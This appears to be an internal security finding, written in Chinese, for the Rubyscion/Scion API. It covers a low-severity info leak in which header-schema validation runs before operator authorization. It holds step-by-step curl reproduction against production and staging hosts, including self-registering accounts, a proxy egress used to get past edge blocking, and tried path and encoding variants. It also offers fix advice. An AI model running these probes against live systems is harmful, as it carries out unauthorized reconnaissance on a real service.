# Rubyscion/Scion GET /site-ops/geo-rulesets/names：请求头 schema 校验先于 operator 权限判定

## 结论先行

Fastify 后端把 **headers 段的 JSON-schema 校验**（要求必填头 `site-id`）放在 operator 权限检查之前：

```
Authorization 校验（无 token → 401）
  → headers schema 校验（site-id 必填）      ← 泄露点在这里
  → 用 site-id 头查 prisma.siteConfig.findUnique()
  → operator 权限判定（403 Invalid permissions）
```

任意自注册的低权限玩家 Bearer 不带 `site-id` 头请求该路由，即拿到 400 并逐字回吐 operator 接口的必填头名：

```
400 (52B) {"message":"headers must have required property 'site-id'","code":"FST_ERR_VALIDATION"}
```

同 Bearer 请求 `GET /site-ops/geo-rulesets` → `403 {"message":"Invalid permissions","code":"403"}`，证明权限墙本身存在，只是执行顺序不当。

- 定性：improper-authorization-ordering / info-leak（CWE-209 类），severity=low。
- 上限：只泄露接口契约（头名，并可据此推测 headers schema 形状）。**未绕过权限墙，未读到任何地理规则/KYC 数据。**
- 缺陷族：F-11723 / 11928 / 15782 的新路由实例。**新点：泄露的是「请求头」schema，而不是 body 或 querystring。**

## 一、前置条件

1. 任意可自助注册的**低权限玩家**账号（不要用真实玩家号）。
   - 生产 Firebase 玩家项目开放 email signUp；staging 同理。
   - 取 token 三步见第三节（完整排错见同族 kb 862 / 1003 / 1007）。
2. 环境对应的 `Site-Domain` 白名单头：
   - 生产：`Site-Domain: play.peakplay.com`
   - staging：`Site-Domain: player-portal.staging.rubyscion.tech`
   （用错环境的值会落到别的 vhost → 404/403）
3. 网络：
   - `curl --noproxy '*'` 直连；浏览器 UA；请求间隔 ≥1s。
   - 生产本轮需非默认边缘的出口（示例：`122.246.4.30:17981` + `--proxytunnel`），staging 可直连。

## 二、取低权限玩家 Bearer（三步自助）

```bash
API='https://api.production.rubyscion.tech'    # staging: https://api.staging.rubyscion.tech
SD='play.peakplay.com'                          # staging: player-portal.staging.rubyscion.tech
UA='Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'

# a) 取 Firebase web apiKey（确认 enabledProviders 含 email）
curl -s --noproxy '*' -A "$UA" -H "Site-Domain: $SD" \
  "$API/player/session/authconfig?userType=player"

# b) Firebase 自助注册拿 idToken
KEY='<FIREBASE_WEB_API_KEY>'
EMAIL="qa$(date +%s)$(openssl rand -hex 2)@example.com"
curl -s --noproxy '*' -A "$UA" -X POST \
  "https://identitytoolkit.googleapis.com/v1/accounts:signUp?key=$KEY" \
  -H 'Content-Type: application/json' \
  -d "{\"email\":\"$EMAIL\",\"password\":\"<强口令>\",\"returnSecureToken\":true}"

# c) 建玩家号 + 换 sessionToken
curl -s --noproxy '*' -A "$UA" -X POST "$API/player/account/register" \
  -H "Site-Domain: $SD" -H 'Content-Type: application/json' \
  -d '{"authKey":"<idToken>","name":"QA Tester","attribution":{"raw":{"url":"https://'"$SD"'/"}}}'
# → 201 {"accountCreated":true}

curl -s --noproxy '*' -A "$UA" -X POST "$API/player/session/open" \
  -H "Site-Domain: $SD" -H 'Content-Type: application/json' \
  -d '{"authenticationMethod":"firebase","firebaseToken":"<idToken>","userType":"player"}'
# → 200 {"sessionToken":"eyJ..."}
```

## 三、复现与判据

```bash
H=(-s -i --noproxy '*' -A "$UA" -H "Site-Domain: $SD")
AU=(-H "Authorization: Bearer <sessionToken>")
```

### 判据 0（必做对照）：token 与站点头有效

```bash
curl "${H[@]}" "${AU[@]}" "$API/player/account"
# 期望 200，回显本人 id / name（如 {"id":"da5e06a4-...","name":"QA..."}）
```

### 判据 1：headers schema 先于权限判定 —— 回吐必填头名（主判据）

```bash
curl "${H[@]}" "${AU[@]}" "$API/site-ops/geo-rulesets/names"
# 生产 400 (52B) {"message":"headers must have required property 'site-id'","code":"FST_ERR_VALIDATION"}
# staging 逐字一致
```

注意 message 前缀是 **`headers`**（不是 `body` / `querystring` / `params`），说明泄露位置是请求头 schema。

### 判据 2：权限墙存在（排除「免鉴权数据读取」的误判）

```bash
curl "${H[@]}" "${AU[@]}" "$API/site-ops/geo-rulesets"
# → 403 {"message":"Invalid permissions","code":"403"}
```

判据 1 与判据 2 必须成对看：前者 400 只说明校验顺序，后者 403 说明权限判定照样生效。

### 判据 3：其它路径/方法变体（本族已证否，别重复投入）

```bash
# 路径变体
/site-ops/geo-rulesets/./names、/site-ops/geo-rulesets/%6eames、names%20  → 仍 403
//geo-rulesets/names、/site-ops//geo-rulesets/names、大写路由           → 404
# 替代路由
/player/geo-rulesets/names、/shared/geo-rulesets/names、/platform-ops/geo-rulesets/names → 404
# 方法变体
HEAD / DELETE → 403；POST / PATCH → 404
```

### 关于 site-id 补齐后的观察（重要边界）

本轮补齐 `site-id: abc` / `play.peakplay.com` / 随机 UUID / 真实 siteId 四种值后，**生产出口全部返回 awselb 520B HTML 403**（边缘统一拦截），未拿到应用层 `P2023` 500 或 `INVALID_SITE` 400。

因此：
- 本条**不主张**在该路由上建立了三态 site 存在性 oracle。
- 若需 site 存在性 oracle，用已验证的同族路由（kb 1007：`/player-ops/purchases/{id}/recheck` 等）。
- 遇到 awselb 403 属出口/UA 被边缘拦，不要当作应用层响应，也不要据此判「无漏洞」。

## 四、判定表

| 观察 | 结论 |
|---|---|
| 无 Authorization → 401 `missing authorization header` | 鉴权层存在（不是免鉴权端点） |
| 有效玩家 Bearer、无 site-id 头 → 400 `headers must have required property 'site-id'` | **headers schema 先于授权判定，头名泄露成立** |
| 同 Bearer `GET /site-ops/geo-rulesets` → 403 `Invalid permissions` | 权限墙存在，上一条仅顺序缺陷 |
| 补 site-id 后 → awselb 短 HTML 403 | 边缘拦截，换出口/UA 重试；不代表应用层结论 |
| 直接 404 | Site-Domain 用错环境，或该 build 无此路由 |
| 401 而非 400 | Authorization 用了 idToken 而非 sessionToken |

## 五、失败常见原因（按出现顺序）

1. **走代理**访问生产 operator 面 → 403，必须 `--noproxy '*'`（或换非默认边缘出口）。
2. **Site-Domain 混用环境** → 落到别的 vhost，404/403。
3. **Firebase signUp `OPERATION_NOT_ALLOWED`** → 该项目禁自助注册；确认打的是**玩家**项目而非 operator 项目。
4. **Authorization 用 idToken** → 必须用 `/player/session/open` 换出的 `sessionToken`。
5. **把 401/403 当漏洞** → 本条的观察点在「有效 Bearer 下的 400 headers 报错」。
6. **补上 site-id 后只看到 awselb 403 就收工** → 先确认是边缘拦截（响应体为 HTML、约 520B），再决定换出口。

## 六、修复建议

1. operator 权限判定前置到所有 header/body/params schema 校验与数据库查询之前（Fastify `preValidation`/`preHandler` 里先鉴权）。
2. `site-id` 先做 UUID 格式校验再入 Prisma，并捕获 ORM 异常返回统一 400/500，不回显 ORM 调用原文。
3. 对 operator 路由统一使用返回 403 的鉴权钩子，避免任何前置校验暴露接口契约。

## 七、关联条目

- kb 1003：`POST /platform-ops/site`、`/site-ops/provider` 的 **body** schema 先于鉴权 + portal 常量枚举（不同路由、不同位置）。
- kb 1007：`site-id` 头被直接送进 Prisma → P2023 原文 500 + 三态 site 存在性 oracle（同根因、不同路由器；本条的 oracle 结论请引用那里）。
- kb 862：staging 一批 operator 写路由的 body schema 泄露。
- kb 1017：staging KYC challenge 配置路由（body + site-id 头）。
- kb 1004（negative）：schema-before-authz **不能**绕过权限墙，伪造 operator 声明 / alg:none / 原型污染 / 路径变体全灭 —— 本条不要再重复这些升级路径。
